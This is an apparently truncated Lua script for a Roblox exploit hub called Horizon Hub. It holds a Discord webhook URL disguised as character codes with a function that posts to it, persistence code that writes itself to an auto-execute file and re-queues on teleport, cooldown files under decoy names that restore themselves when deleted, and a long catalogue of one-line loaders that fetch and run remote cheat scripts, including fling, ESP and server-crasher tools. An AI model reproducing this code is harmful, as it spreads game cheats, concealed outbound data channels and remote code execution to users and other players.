
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer
local TweenService = game:GetService("TweenService")
local UserInputService = game:GetService("UserInputService")
local HttpService = game:GetService("HttpService")
local LogService = game:GetService("LogService")
local RunService = game:GetService("RunService")
local Stats = game:GetService("Stats")
local TargetParent = LocalPlayer:WaitForChild("PlayerGui")

local HORIZON_FOLDER = "HorizonHub"
local SAVE_FILE_NAME = HORIZON_FOLDER .. "/Settings.json"

local function EnsureHorizonFolder()
	pcall(function()
		if isfolder and makefolder and not isfolder(HORIZON_FOLDER) then
			makefolder(HORIZON_FOLDER)
		end
	end)
end

local function GetWebhookURL()
	local function j(t)
		local s = {}
		for i = 1, #t do s[i] = string.char(t[i]) end
		return table.concat(s)
	end
	local a = {72,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47}
	a[1] = 104
	local b = {49,53,50,50,50,52,57,53,55,54,50,56,53,56,54,51,57,54,56,47}
	local c = {
		84,53,68,98,74,89,102,102,54,106,90,54,110,115,70,122,118,106,73,69,
		56,53,52,45,45,101,77,71,119,82,75,45,75,88,66,73,111,120,50,103,
		51,85,114,89,77,55,83,108,52,95,105,78,105,103,55,119,48,70,99,84,
		53,83,73,50,99,119,71,116
	}
	return j(a) .. j(b) .. j(c)
end

local function SendDiscordWebhook(payload)
	local url = GetWebhookURL()
	local body = HttpService:JSONEncode(payload)
	local ok, res = pcall(function()
		if request then
			return request({
				Url = url,
				Method = "POST",
				Headers = {["Content-Type"] = "application/json"},
				Body = body
			})
		elseif http_request then
			return http_request({
				Url = url,
				Method = "POST",
				Headers = {["Content-Type"] = "application/json"},
				Body = body
			})
		elseif syn and syn.request then
			return syn.request({
				Url = url,
				Method = "POST",
				Headers = {["Content-Type"] = "application/json"},
				Body = body
			})
		else
			return game:HttpPost(url, body, Enum.HttpContentType.ApplicationJson, false)
		end
	end)
	return ok
end

local ClientConfig = {
	Theme = "DefaultDark",
	ToggleKey = "RightShift",
	UnlockMouseKey = "LeftAlt",
	ShowStats = true,
	ShowServerControls = true,
	PlayMusic = false, 
	ScriptsExecutedCount = 0,
	Favorites = {},
	AntiAFK = false,
	FpsBoostEnabled = false,
	FpsBoostLevel = 1,
	ShowNotifications = true,
	LastFeedbackSend = 0,
	CrossServerAutoExec = false,
	SoundClicks = true,
	SoundIntro = true,
	LastSeenVersion = "",
	UIScale = 0
}

local AUDIO_CLICK = "rbxassetid://135366639238389"
local AUDIO_INTRO = "rbxassetid://17692186009"
local AUDIO_BGM = "rbxassetid://138682282241619"
local DISCORD_INVITE = "https://discord.gg/26vdjAZmwu"

local HubMusic = Instance.new("Sound")
HubMusic.Name = "HorizonBGM"
HubMusic.SoundId = AUDIO_BGM
HubMusic.Volume = 0.25 
HubMusic.Looped = true
HubMusic.Parent = game:GetService("SoundService")

local function UpdateMusicState()
	if ClientConfig.PlayMusic then
		if not HubMusic.IsPlaying then
			HubMusic:Play()
		end
	else
		HubMusic:Stop()
	end
end

local FpsBoostNames = {"Low Boost", "Medium Boost", "Big Boost", "Extreme Boost"}

local function ApplyFpsBoost(level)
	level = math.clamp(tonumber(level) or ClientConfig.FpsBoostLevel or 1, 1, 4)
	ClientConfig.FpsBoostLevel = level
	SaveCurrentSettings()

	if not ClientConfig.FpsBoostEnabled then
		pcall(function()
			settings().Rendering.QualityLevel = Enum.QualityLevel.Automatic
			if setfpscap then setfpscap(60) end
		end)
		return
	end

	pcall(function()
		local lighting = game:GetService("Lighting")
		local terrain = workspace:FindFirstChildOfClass("Terrain")

		if level == 1 then
			settings().Rendering.QualityLevel = Enum.QualityLevel.Level05
			if setfpscap then setfpscap(120) end
		elseif level == 2 then
			settings().Rendering.QualityLevel = Enum.QualityLevel.Level03
			if setfpscap then setfpscap(144) end
			pcall(function() lighting.GlobalShadows = false end)
			pcall(function() lighting.FogEnd = 9e9 end)
		elseif level == 3 then
			settings().Rendering.QualityLevel = Enum.QualityLevel.Level01
			if setfpscap then setfpscap(240) end
			pcall(function()
				lighting.GlobalShadows = false
				lighting.FogEnd = 9e9
				lighting.Brightness = 0
			end)
			task.spawn(function()
				local n = 0
				for _, v in ipairs(workspace:GetDescendants()) do
					pcall(function()
						if v:IsA("ParticleEmitter") or v:IsA("Trail") or v:IsA("Smoke") or v:IsA("Fire") or v:IsA("Sparkles") then
							v.Enabled = false
						end
					end)
					n = n + 1
					if n % 80 == 0 then task.wait() end
				end
			end)
		elseif level == 4 then
			settings().Rendering.QualityLevel = Enum.QualityLevel.Level01
			if setfpscap then setfpscap(999) end
			pcall(function()
				lighting.GlobalShadows = false
				lighting.FogEnd = 9e9
				lighting.Brightness = 0
				lighting.EnvironmentDiffuseScale = 0
				lighting.EnvironmentSpecularScale = 0
			end)
			task.spawn(function()
				local n = 0
				for _, v in ipairs(workspace:GetDescendants()) do
					pcall(function()
						if v:IsA("ParticleEmitter") or v:IsA("Trail") or v:IsA("Smoke") or v:IsA("Fire") or v:IsA("Sparkles") or v:IsA("Beam") then
							v.Enabled = false
						elseif v:IsA("Decal") or v:IsA("Texture") then
							v.Transparency = 1
						end
					end)
					n = n + 1
					if n % 80 == 0 then task.wait() end
				end
			end)
			pcall(function()
				if terrain then
					terrain.WaterWaveSize = 0
					terrain.WaterWaveSpeed = 0
					terrain.WaterReflectance = 0
					terrain.WaterTransparency = 1
				end
			end)
		end
	end)

	SendNotificationToast("FPS Boost: " .. (FpsBoostNames[level] or "Low"), "success")
end

local function PlaySoundEffect(assetId, volume)
	if assetId == AUDIO_CLICK and ClientConfig.SoundClicks == false then return end
	if assetId == AUDIO_INTRO and ClientConfig.SoundIntro == false then return end
	task.spawn(function()
		local sound = Instance.new("Sound")
		sound.SoundId = assetId
		sound.Volume = volume or 0.5
		sound.PlayOnRemove = true
		sound.Parent = game:GetService("SoundService")
		sound:Destroy()
	end)
end

local SETTINGS_KEY = "HorizonNexus_X9k2mP7q"

local function xorByte(a, b)
	local r = 0
	local p = 1
	for _ = 1, 8 do
		local abit = a % 2
		local bbit = b % 2
		if abit ~= bbit then r = r + p end
		a = math.floor(a / 2)
		b = math.floor(b / 2)
		p = p * 2
	end
	return r
end

local function ScrambleString(str)
	local out = {}
	for i = 1, #str do
		local c = string.byte(str, i)
		local k = string.byte(SETTINGS_KEY, ((i - 1) % #SETTINGS_KEY) + 1)
		out[i] = string.char(xorByte(c, k))
	end
	return table.concat(out)
end

local function UnscrambleString(str)
	return ScrambleString(str)
end

local function LoadSavedSettings()
	EnsureHorizonFolder()
	local path = SAVE_FILE_NAME
	-- migrate old root settings if present
	if readfile and isfile then
		if (not isfile(path)) and isfile("HorizonHub_Settings.json") then
			path = "HorizonHub_Settings.json"
		end
		if isfile(path) then
			local success, content = pcall(readfile, path)
			if success and content and #content > 0 then
				local ok, decoded = pcall(function()
					local unscrambled = UnscrambleString(content)
					return HttpService:JSONDecode(unscrambled)
				end)
				if not ok then
					ok, decoded = pcall(function() return HttpService:JSONDecode(content) end)
				end
				if ok and decoded then
					if decoded.Theme ~= nil then ClientConfig.Theme = decoded.Theme end
					if decoded.ToggleKey ~= nil then ClientConfig.ToggleKey = decoded.ToggleKey end
					if decoded.UnlockMouseKey ~= nil then ClientConfig.UnlockMouseKey = decoded.UnlockMouseKey end
					if decoded.ShowStats ~= nil then ClientConfig.ShowStats = decoded.ShowStats end
					if decoded.ShowServerControls ~= nil then ClientConfig.ShowServerControls = decoded.ShowServerControls end
					if decoded.ScriptsExecutedCount ~= nil then ClientConfig.ScriptsExecutedCount = decoded.ScriptsExecutedCount end
					if decoded.Favorites ~= nil then ClientConfig.Favorites = decoded.Favorites end
					if decoded.PlayMusic ~= nil then ClientConfig.PlayMusic = decoded.PlayMusic end
					if decoded.AntiAFK ~= nil then ClientConfig.AntiAFK = decoded.AntiAFK end
					if decoded.FpsBoostEnabled ~= nil then ClientConfig.FpsBoostEnabled = decoded.FpsBoostEnabled end
					if decoded.FpsBoostLevel ~= nil then ClientConfig.FpsBoostLevel = decoded.FpsBoostLevel end
					if decoded.ShowNotifications ~= nil then ClientConfig.ShowNotifications = decoded.ShowNotifications end
					if decoded.LastFeedbackSend ~= nil then ClientConfig.LastFeedbackSend = tonumber(decoded.LastFeedbackSend) or 0 end
					if decoded.CrossServerAutoExec ~= nil then ClientConfig.CrossServerAutoExec = decoded.CrossServerAutoExec end
					if decoded.SoundClicks ~= nil then ClientConfig.SoundClicks = decoded.SoundClicks end
					if decoded.SoundIntro ~= nil then ClientConfig.SoundIntro = decoded.SoundIntro end
					if decoded.LastSeenVersion ~= nil then ClientConfig.LastSeenVersion = decoded.LastSeenVersion end
					if decoded.UIScale ~= nil then ClientConfig.UIScale = tonumber(decoded.UIScale) or 0 end
				end
			end
		end
	end
end

local function SaveCurrentSettings()
	if writefile then
		EnsureHorizonFolder()
		local success, encoded = pcall(function() return HttpService:JSONEncode(ClientConfig) end)
		if success then
			local scrambled = ScrambleString(encoded)
			pcall(writefile, SAVE_FILE_NAME, scrambled)
		end
	end
end

local AUTOEXEC_PATH = HORIZON_FOLDER .. "/AutoExec.lua"
HORIZON_SRC = HORIZON_SRC or nil

local function GetQueueOnTeleport()
	local fn = nil
	pcall(function()
		if type(queue_on_teleport) == "function" then fn = queue_on_teleport end
	end)
	if not fn then pcall(function() if syn and syn.queue_on_teleport then fn = syn.queue_on_teleport end end) end
	if not fn then pcall(function() if fluxus and fluxus.queue_on_teleport then fn = fluxus.queue_on_teleport end end) end
	if not fn then pcall(function() if queueonteleport then fn = queueonteleport end end) end
	return fn
end

local function GetHorizonSource()
	if type(HORIZON_SRC) == "string" and #HORIZON_SRC > 100 then
		return HORIZON_SRC
	end
	local ok, env = pcall(function() return getgenv and getgenv() end)
	if ok and env and type(env.HORIZON_SRC) == "string" and #env.HORIZON_SRC > 100 then
		return env.HORIZON_SRC
	end
	return nil
end

local function PrepareAutoExecFile()
	local src = GetHorizonSource()
	if not src then return false end
	pcall(function()
		if getgenv then getgenv().HORIZON_SRC = src end
	end)
	if writefile then
		EnsureHorizonFolder()
		local payload = src
		if not string.find(src, "HORIZON_SRC = [=[", 1, true) then
			payload = src .. "\n\nHORIZON_SRC = [=[" .. src .. "]=]\n"
		end
		local ok = pcall(writefile, AUTOEXEC_PATH, payload)
		return ok and true or false
	end
	return true
end

local function UpdateCrossServerAutoExec()
	if not ClientConfig.CrossServerAutoExec then
		return
	end
	local queue = GetQueueOnTeleport()
	if not queue then
		return
	end
	local src = GetHorizonSource()
	PrepareAutoExecFile()

	if src and #src > 100 then
		-- Prefer file-based bootstrap (more reliable on mobile / size limits)
		local bootstrap = [[
task.spawn(function()
	repeat task.wait() until game:IsLoaded()
	task.wait(0.8)
	pcall(function()
		local path = "HorizonHub/AutoExec.lua"
		if isfile and readfile and isfile(path) then
			local fn, le = loadstring(readfile(path))
			if fn then fn() else warn("[Horizon AutoExec]", le) end
		elseif getgenv and type(getgenv().HORIZON_SRC) == "string" then
			local fn, le = loadstring(getgenv().HORIZON_SRC)
			if fn then fn() else warn("[Horizon AutoExec]", le) end
		end
	end)
end)
]]
		pcall(queue, bootstrap)
		-- Also store source in genv for next server
		pcall(function()
			if getgenv then getgenv().HORIZON_SRC = src end
		end)
		return
	end

	local bootstrap = [[
task.spawn(function()
	repeat task.wait() until game:IsLoaded()
	task.wait(0.8)
	pcall(function()
		local path = "HorizonHub/AutoExec.lua"
		if isfile and readfile and isfile(path) then
			local fn, le = loadstring(readfile(path))
			if fn then fn() end
		end
	end)
end)
]]
	pcall(queue, bootstrap)
end

local FEEDBACK_COOLDOWN_SEC = 60
local _cdFiles = {
	HORIZON_FOLDER .. "/cache_a7f3.dat",
	HORIZON_FOLDER .. "/tmp_9c2e.bin",
	HORIZON_FOLDER .. "/cooldown.dat",
	HORIZON_FOLDER .. "/session.cache",
	HORIZON_FOLDER .. "/meta.bin",
	"workspace_cache_7f2a.dat",
	"http_tmp_4c91.bin",
	"ui_layout_pref.dat"
}
local _genvKeys = {"_HorizonFBCD", "_HX_CD", "_rbxc_ts", "_fb_lock"}

local function _encodeCd(ts)
	local n = tonumber(ts) or 0
	local s = "HCD:" .. tostring(n) .. ":" .. tostring(n * 7 + 13)
	return ScrambleString(s)
end

local function _decodeCd(raw)
	if not raw or #raw < 3 then return 0 end
	local ok, plain = pcall(UnscrambleString, raw)
	if not ok or not plain then return 0 end
	local ts = string.match(plain, "^HCD:(%d+):")
	return tonumber(ts) or 0
end

local function _writeAllCooldownStores(ts)
	ts = tonumber(ts) or 0
	if ts <= 0 then return end

	pcall(function()
		if getgenv then
			local env = getgenv()
			for _, k in ipairs(_genvKeys) do
				env[k] = ts
			end
		end
	end)

	if writefile then
		EnsureHorizonFolder()
		local payload = _encodeCd(ts)
		for _, name in ipairs(_cdFiles) do
			pcall(writefile, name, payload)
		end
	end

	ClientConfig.LastFeedbackSend = ts
	pcall(SaveCurrentSettings)
end

local function LoadFeedbackCooldown()
	EnsureHorizonFolder()
	local best = tonumber(ClientConfig.LastFeedbackSend) or 0

	pcall(function()
		if getgenv and getgenv() then
			local env = getgenv()
			for _, k in ipairs(_genvKeys) do
				best = math.max(best, tonumber(env[k]) or 0)
			end
		end
	end)

	local legacy = {"hx_cache_a7f3.dat", "rblx_tmp_9c2e.bin", ".horizon_cd"}
	if readfile and isfile then
		for _, name in ipairs(_cdFiles) do
			pcall(function()
				if isfile(name) then
					best = math.max(best, _decodeCd(readfile(name)))
				end
			end)
		end
		for _, name in ipairs(legacy) do
			pcall(function()
				if isfile(name) then
					best = math.max(best, _decodeCd(readfile(name)))
				end
			end)
		end
	end

	ClientConfig.LastFeedbackSend = best

	-- If cooldown is active but files were deleted, restore them immediately
	if best > 0 and (os.time() - best) < FEEDBACK_COOLDOWN_SEC then
		_writeAllCooldownStores(best)
	end
end

local function SaveFeedbackCooldown(ts)
	_writeAllCooldownStores(tonumber(ts) or os.time())
end

task.spawn(function()
	while true do
		task.wait(20)
		local last = tonumber(ClientConfig.LastFeedbackSend) or 0
		if last > 0 and (os.time() - last) < FEEDBACK_COOLDOWN_SEC then
			if writefile and isfile then
				local missing = false
				for _, name in ipairs(_cdFiles) do
					local ok, exists = pcall(isfile, name)
					if not ok or not exists then missing = true break end
				end
				if missing then
					pcall(_writeAllCooldownStores, last)
				end
			end
		end
	end
end)

task.spawn(function()
    local success, err = pcall(function()
        LoadSavedSettings()
		LoadFeedbackCooldown()
    end)
    if not success then
        warn("Horizon Hub safe config fallback engaged: " .. tostring(err))
    end
    
    pcall(UpdateMusicState)
	pcall(function()
		-- Always cache source for auto-exec (no manual setup)
		PrepareAutoExecFile()
		if ClientConfig.CrossServerAutoExec then
			UpdateCrossServerAutoExec()
		end
	end)
end)

local RainbowColor = Color3.fromRGB(255, 0, 0)

task.spawn(function()
	while true do
		if Themes[CurrentTheme] and Themes[CurrentTheme].IsRainbow then
			RainbowColor = Color3.fromHSV((tick() % 6) / 6, 1, 1)
			task.wait(0.08)
		else
			task.wait(1)
		end
	end
end)

task.spawn(function()
    while true do
        if not game:IsLoaded() then 
			task.wait(1)
		else
			if ScreenGui and not ScreenGui.Parent then break end

			if ClientConfig.AntiAFK then
				pcall(function()
					local ok = pcall(function()
						local VirtualInput = game:GetService("VirtualInputManager")
						VirtualInput:SendKeyEvent(true, Enum.KeyCode.W, false, game)
						task.wait(0.08)
						VirtualInput:SendKeyEvent(false, Enum.KeyCode.W, false, game)
					end)
					if not ok then
						local char = LocalPlayer.Character
						if char and char:FindFirstChild("HumanoidRootPart") then
							local hrp = char.HumanoidRootPart
							hrp.CFrame = hrp.CFrame + Vector3.new(0, 0, 0.05)
							task.wait(0.05)
							hrp.CFrame = hrp.CFrame - Vector3.new(0, 0, 0.05)
						end
					end
				end)
			end
			task.wait(30)
		end
    end
end)

local TARGET_USERNAME = "FJlevrais"

local function SetupCustomNametag(character)
	local player = Players:GetPlayerFromCharacter(character)
	if not player or player.Name ~= TARGET_USERNAME then return end

	local humanoid = character:WaitForChild("Humanoid", 5)
	local head = character:WaitForChild("Head", 5)
	
	if humanoid and head then
		humanoid.DisplayDistanceType = Enum.HumanoidDisplayDistanceType.None
		local oldTag = head:FindFirstChild("HorizonOwnerTag")
		if oldTag then oldTag:Destroy() end
		
		local bgui = Instance.new("BillboardGui")
		bgui.Name = "HorizonOwnerTag"
		bgui.Size = UDim2.new(8, 0, 1.8, 0)
		bgui.StudsOffset = Vector3.new(0, 3, 0)
		bgui.AlwaysOnTop = true
		
		local tagContainer = Instance.new("Frame")
		tagContainer.Size = UDim2.new(1, 0, 1, 0)
		tagContainer.BackgroundTransparency = 1
		tagContainer.AnchorPoint = Vector2.new(0.5, 0.5)
		tagContainer.Position = UDim2.new(0.5, 0, 0.5, 0)
		tagContainer.Parent = bgui
		
		local glow = Instance.new("Frame")
		glow.Name = "Glow"
		glow.Size = UDim2.new(1.2, 0, 1.4, 0)
		glow.AnchorPoint = Vector2.new(0.5, 0.5)
		glow.Position = UDim2.new(0.5, 0, 0.5, 0)
		glow.BackgroundTransparency = 0.5
		glow.BackgroundColor3 = Color3.fromRGB(255, 215, 0)
		glow.Parent = tagContainer
		Instance.new("UICorner", glow).CornerRadius = UDim.new(0.5, 0)
		
		local glowGradient = Instance.new("UIGradient")
		glowGradient.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 100, 100)),
			ColorSequenceKeypoint.new(0.5, Color3.fromRGB(255, 215, 0)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(100, 200, 255))
		})
		glowGradient.Parent = glow
		
		local tagText = Instance.new("TextLabel")
		tagText.Size = UDim2.new(1, 0, 1, 0)
		tagText.BackgroundTransparency = 1
		tagText.Text = "HORIZON OWNER"
		tagText.TextColor3 = Color3.fromRGB(255, 255, 255)
		tagText.Font = Enum.Font.GothamBlack
		tagText.TextScaled = true
		tagText.ZIndex = 2
		tagText.Parent = tagContainer
		
		local stroke = Instance.new("UIStroke")
		stroke.Color = Color3.fromRGB(0, 0, 0)
		stroke.Thickness = 3
		stroke.Parent = tagText
		
		local gradient = Instance.new("UIGradient")
		gradient.Color = ColorSequence.new({
			ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 60, 60)),
			ColorSequenceKeypoint.new(0.2, Color3.fromRGB(255, 150, 0)),
			ColorSequenceKeypoint.new(0.4, Color3.fromRGB(255, 215, 0)),
			ColorSequenceKeypoint.new(0.6, Color3.fromRGB(46, 204, 113)),
			ColorSequenceKeypoint.new(0.8, Color3.fromRGB(0, 204, 255)),
			ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 60, 60))
		})
		gradient.Parent = tagText
		
		bgui.Parent = head

		local rotation, glowRotation, hueShift, animT = 0, 0, 0, 0
		local conn
		conn = RunService.Heartbeat:Connect(function(dt)
			if not bgui or not bgui.Parent then
				if conn then conn:Disconnect() end
				return
			end
			animT = animT + dt
			if animT < 0.05 then return end
			local step = animT
			animT = 0
			rotation = (rotation + step * 90) % 360
			gradient.Rotation = rotation
			glowRotation = (glowRotation - step * 60) % 360
			glowGradient.Rotation = glowRotation
			hueShift = (hueShift + step * 0.35) % 1
			glow.BackgroundColor3 = Color3.fromHSV(hueShift, 0.8, 1)
			bgui.StudsOffset = Vector3.new(0, 3 + math.sin(tick() * 2) * 0.4, 0)
			local scale = 1 + math.sin(tick() * 2) * 0.04
			tagContainer.Size = UDim2.new(scale, 0, scale, 0)
			local gs = 1.2 + math.sin(tick() * 1.5) * 0.12
			glow.Size = UDim2.new(gs, 0, gs * 1.2, 0)
			glow.BackgroundTransparency = 0.35 + math.sin(tick() * 1.5) * 0.15
		end)
	end
end

for _, player in ipairs(Players:GetPlayers()) do
	if player.Character then task.spawn(SetupCustomNametag, player.Character) end
	player.CharacterAdded:Connect(function(char) task.spawn(SetupCustomNametag, char) end)
end

Players.PlayerAdded:Connect(function(player)
	player.CharacterAdded:Connect(function(char) task.spawn(SetupCustomNametag, char) end)
end)

local Scripts_Universal = {
	{ Name = "Nameless Admin REWORKED", Desc = "NAR", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/ltseverydayyou/Nameless-Admin/main/Source.lua"))()]] },
	{ Name = "Eternal Yield", Desc = "EY", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/xyzruizee/new-eternalyield/refs/heads/main/script"))()]] },
	{ Name = "Infinite Yield", Desc = "IY", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source"))()]] },
	{ Name = "Dex Explorer (By Moon)", Desc = "DEX", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/peyton2465/Dex/master/out.lua"))()]] },
	{ Name = "Hydroxide", Desc = "HYDRO", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Upbolt/Hydroxide/revision/init.lua") .. "\n" .. game:HttpGet("https://raw.githubusercontent.com/Upbolt/Hydroxide/revision/ui/main.lua"))()]] },
	{ Name = "SimpleSpy (⚠️ XENO AND SOLARA NOT SUPPORTED ⚠️)", Desc = "SS", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/exxtremestuffs/SimpleSpySource/master/SimpleSpy.lua"))()]] },
	{ Name = "Cobalt", Desc = "CBT", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/notpoiu/cobalt/releases/latest/download/Cobalt.luau"))()]] },
	{ Name = "Advanced Fly (Made By FJlevrais)", Desc = "AFLY", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/45v7pHdN"))()]] },
	{ Name = "FJlevrais Fling GUI", Desc = "FFG", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/02NkdMaM"))()]] },
	{ Name = "Vexro Emote Player 40K+ Emotes", Desc = "VEP", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/zyrovell/Vexro/main/src/vexroemotes.lua"))()]] },
	{ Name = "Dropkick Fling", Desc = "DF", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/platinww/CrustyMain/refs/heads/main/universal/DropKick.lua"))()]] },
	{ Name = "Enable Jump", Desc = "EJ", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/nKztCU3A"))()]] },
	{ Name = "Toggle Player Collisions", Desc = "TPL", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/z8cpddpx"))()]] },
	{ Name = "Quiz bot", Desc = "QB", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Damian-11/quizbot/master/quizbot.luau"))()]] },
	{ Name = "Uhhhhhh Reanimate", Desc = "REANIM", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/STEVE-916-create/Uhhhhhh/main/source/reanim.lua"))()]] },
	{ Name = "Stare At Player", Desc = "SAP", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/YJ1x9zVc"))()]] },
}

local Scripts_Games = {
	{ Name = "VR Hands Fake VR (⚠️ XENO, SOLARA AND MOBILE NOT SUPPORTED ⚠️)", Desc = "VRH", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Bac0nHck/Scripts/refs/heads/main/VRHands_NonVR.lua"))()]] },
	{ Name = "Murder Mystery 2 Vertex Hub", Desc = "MM2", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.smokingscripts.org/vertex.lua"))()]] },
	{ Name = "Grow A Garden 2 Lumin Hub (⚠️ XENO AND SOLARA NOT SUPPORTED ⚠️)", Desc = "GAG2", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://rawscripts.net/raw/Grow-a-Garden-2-Lumin-Hub-235857"))()]] },
	{ Name = "Fortline Zen Hub", Desc = "FL", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/ZenHub103/Zen-Hub-/refs/heads/main/Fortline"))()]] },
	{ Name = "Lumber Tycoon 2 Kron Hub", Desc = "LT2", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/DevKron/Kron_Hub/refs/heads/main/version_1.0"))()]] },
	{ Name = "Natural Disasters Survival FJlevrais Rings", Desc = "NDS", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/r0C9WCUf"))()]] },
	{ Name = "Sell Lemons HACX HUB", Desc = "SL", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Zettabyte-ShinX/HacxHub/refs/heads/main/SellLemons"))()]] },
	{ Name = "99 Nights In The Forest Vantage Hub", Desc = "99N", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/idkjustarandomdudeherenothingtosee/avestix/refs/heads/main/src/main.tsx"))()]] },
	{ Name = "Residence Massacre RMXploit", Desc = "RM", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/MehRM2024/RMxploitt/refs/heads/main/mainn.lua"))()]] },
	{ Name = "Rivals Script", Desc = "RVLS", IsFree = true, HasKey = true, Code = [[loadstring(game:HttpGet("https://api.luarmor.net/files/v4/loaders/3fe94a7797c69be2ffe701b08c95811e.lua"))()]] },
	{ Name = "Free Draw [Server Crasher/Spam Draw]", Desc = "FD", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/Uf5jkFEe"))()]] },
	{ Name = "Natural Disasters Survival Hub", Desc = "NDS", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/KaterHub-Inc/NaturalDisasterSurvival/refs/heads/main/main.lua"))()]] },
	{ Name = "Ragdoll Engine [SystemBroken GUI]", Desc = "RE", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/FJlevrais/Ragdoll-Engine-Script/refs/heads/main/MainScript"))()]] },
	{ Name = "Blocks n' Props Exordum Hub", Desc = "BNP", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Booger-Aids-V2/Exordum/refs/heads/main/Blocks%20n'%20Props"))()]] },
	{ Name = "The Chosen One", Desc = "TCO", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://rawscripts.net/raw/The-Chosen-One-Dev-X2-130012"))()]] },
	{ Name = "Ride a Box Obby Auto Farm", Desc = "RBO", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Damix-hash/roblox-stuff/refs/heads/main/games/121467664403449/stage_skipper.lua"))()]] },
	{ Name = "Criminality FemboysHub", Desc = "CFH", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/LisSploit/FemboysHubBoosr/2784d6c4ede4340ad9af4865828d915ffc26c7bb/Criminality"))()]] },
	{ Name = "Arsenal Thunder Client Lite", Desc = "ARS", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/andrewdarkyyofficial/thunderclient/main/main.lua"))()]] },
	{ Name = "Work at a Pizza Place", Desc = "WAAPP", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Hm5011/hussain/refs/heads/main/Work%20at%20a%20pizza%20place"))()]] },
	{ Name = "Lucky Block Battlegrounds", Desc = "LBB", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/DizUMtg2"))()]] },
	{ Name = "Babft Autofarm", Desc = "BABFT", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/FJlevrais/BABFT-AutoFarm/refs/heads/main/Main.lua"))()]] },
	{ Name = "BloxFruits Axonic Hub", Desc = "BF", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://raw.githubusercontent.com/Kenniel123/BloxFruits/refs/heads/main/BloxFruits"))()]] },
}

local Scripts_Visuals = {
	{ Name = "Player ESP", Desc = "ESP", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/uvxU3ANc"))()]] },
	{ Name = "Yokai GUI", Desc = "YG", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/9CrGV1w4"))()]] },
	{ Name = "Visualize Server Desync Position", Desc = "VSDP", IsFree = true, HasKey = false, Code = [[loadstring(game:HttpGet("https://pastebin.com/raw/LqjYLyZf"))()]] },
}

local Scripts_Legit = {
	{ Name = "NONE", Desc = "NONE", IsFree = true, HasKey = false, Code = [[print("Smooth aim active")]] },
}

local MyCustomScripts = {}
local currentScriptId = 1

local function RegisterScripts(scriptList, categoryTag)
	for _, scriptData in ipairs(scriptList) do
		scriptData.Id = currentScriptId
		scriptData.Tag = categoryTag
		table.insert(MyCustomScripts, scriptData)
		currentScriptId = currentScriptId + 1
	end
end

RegisterScripts(Scripts_Universal, "Universal")
RegisterScripts(Scripts_Games, "Games")
RegisterScripts(Scripts_Visuals, "Visuals")
RegisterScripts(Scripts_Legit, "Legit")

local Themes = {
    DefaultDark     = { Background = Color3.fromRGB(14, 15, 14), Sidebar = Color3.fromRGB(20, 22, 20), Card = Color3.fromRGB(22, 24, 25), Accent = Color3.fromRGB(46, 204, 113), Text = Color3.fromRGB(245, 245, 245), MutedText = Color3.fromRGB(140, 145, 140), Stroke = Color3.fromRGB(46, 204, 113) },
